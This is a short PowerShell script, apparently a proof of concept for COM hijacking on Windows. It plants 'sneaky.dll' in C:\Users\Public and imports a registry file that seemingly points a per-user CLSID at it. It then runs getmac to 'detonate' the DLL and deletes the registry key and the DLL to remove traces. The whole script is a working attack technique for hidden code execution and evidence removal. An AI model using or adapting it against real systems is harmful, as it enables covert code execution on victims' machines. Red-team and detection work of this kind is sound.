Write-Host "`n[.] Planting it to C:\Users\Public...`n" -ForegroundColor Yellow

Copy-Item sneaky.dll C:\Users\Public\sneaky.dll -Force

Write-Host "`n[.] Setting up registry...`n" -ForegroundColor Yellow

reg import update.reg


Write-Host "`n[+] Detonation in 5 seconds :-)`n" -ForegroundColor Green

Start-Sleep -Seconds 5

getmac


Write-Host "`n[.] Cleaning up...`n" -ForegroundColor Yellow

Remove-Item -Path "HKCU:\Software\Classes\CLSID\{4590F811-1D3A-11D0-891F-00AA004B2E24}" -Recurse -Force
del -Force C:\Users\Public\sneaky.dll
